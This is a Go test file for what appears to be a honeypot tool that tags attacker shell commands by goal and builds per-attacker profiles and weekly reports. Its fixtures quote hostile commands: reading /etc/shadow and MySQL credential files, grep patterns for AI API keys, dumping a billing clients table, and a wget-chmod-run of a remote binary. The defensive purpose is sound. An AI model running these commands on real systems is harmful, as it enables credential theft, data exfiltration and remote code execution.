package main

import (
	"reflect"
	"strings"
	"testing"
)

// The commands of the bot that went for the billing database on 14 Dec.
var billingHunter = []string{
	"uname -a",
	"cat /etc/shadow 2>/dev/null",
	"cat /root/.my.cnf 2>/dev/null; cat ~/.my.cnf 2>/dev/null",
	`grep -rhoE '(sk-ant-[A-Za-z0-9_-]{20,}|sk-or-v1-[a-f0-9]{32,}|AIza[0-9A-Za-z_-]{30,})' /home /root /var/www 2>/dev/null`,
	`grep -rnE "DB_USER|DB_PASSWORD|DATABASE_URL" /var/www 2>/dev/null`,
	`mysql -N -B -e "SELECT CONCAT('DBROW:', schema_name) FROM information_schema.SCHEMATA" 2>/dev/null`,
	`mysql -N -B -e 'SELECT * FROM clients' billing 2>/dev/null | head -50`,
}

func TestIntentsOfCommands(t *testing.T) {
	got := intentsOf(billingHunter)
	want := []string{"data", "aikeys", "dbcreds", "syspass", "recon"}
	if !reflect.DeepEqual(got, want) {
		t.Fatalf("got %v, want %v (most serious first)", got, want)
	}
	if got := intentsOf([]string{"mysql -e 'select 1'", "echo hi"}); len(got) != 0 {
		t.Fatalf("no goal in a connection check: %v", got)
	}
	if got := intentsOf([]string{"cd /tmp; wget http://1.2.3.4/x; chmod +x x; ./x", "crontab -l"}); !reflect.DeepEqual(got, []string{"persist", "payload"}) {
		t.Fatalf("got %v", got)
	}
	if l := intentLabels([]string{"data", "aikeys"}); !reflect.DeepEqual(l, []string{"Customer data", "AI API keys"}) {
		t.Fatalf("labels: %v", l)
	}
}

func TestIntentsOnProfileLiveAndDossier(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 99
	b.onShell(`{"event":{"Protocol":"SSH","SourceIp":"5.5.5.5","Status":"Start","ID":"s1"}}`)
	b.onShell(shellLine("Interaction", "cat /etc/passwd"))
	b.onShell(directLine("d1", "cat /root/.my.cnf"))
	b.mu.Lock()
	defer b.mu.Unlock()
	p := b.S.Profiles["5.5.5.5"]
	if p == nil || !reflect.DeepEqual(p.Intents, []string{"dbcreds", "syspass"}) {
		t.Fatalf("profile intents, one-off commands included: %+v", p)
	}
	for _, s := range b.liveView() {
		want := []string{"syspass"}
		if s.OneOff {
			want = []string{"dbcreds"}
		}
		if !reflect.DeepEqual(s.Intents, want) {
			t.Fatalf("live %s: %v, want %v", s.ID, s.Intents, want)
		}
	}
	if d := b.dossier("5.5.5.5"); !reflect.DeepEqual(d["intents"], []string{"Database credentials", "System passwords and SSH keys"}) {
		t.Fatalf("dossier intents: %v", d["intents"])
	}
}

func TestWeeklyIntentsCountAttackers(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 99
	for i, ip := range []string{"5.5.5.5", "5.5.5.5", "6.6.6.6"} {
		b.onShell(`{"event":{"Protocol":"SSH","SourceIp":"` + ip + `","Status":"Start","ID":"x` + string(rune('0'+i)) + `","Command":"cat /etc/shadow","CommandOutput":"ok"}}`)
	}
	b.mu.Lock()
	n := len(b.wk.IntentIPs["syspass"])
	md := renderReport(b.wk, nil, Seen{}, nil, testMeta)
	b.mu.Unlock()
	if n != 2 {
		t.Fatalf("attackers after system passwords: %d, want 2", n)
	}
	if !strings.Contains(md, "## What they were after") || !strings.Contains(md, "| System passwords and SSH keys | 2 |") {
		t.Fatalf("report section missing:\n%s", md)
	}
}
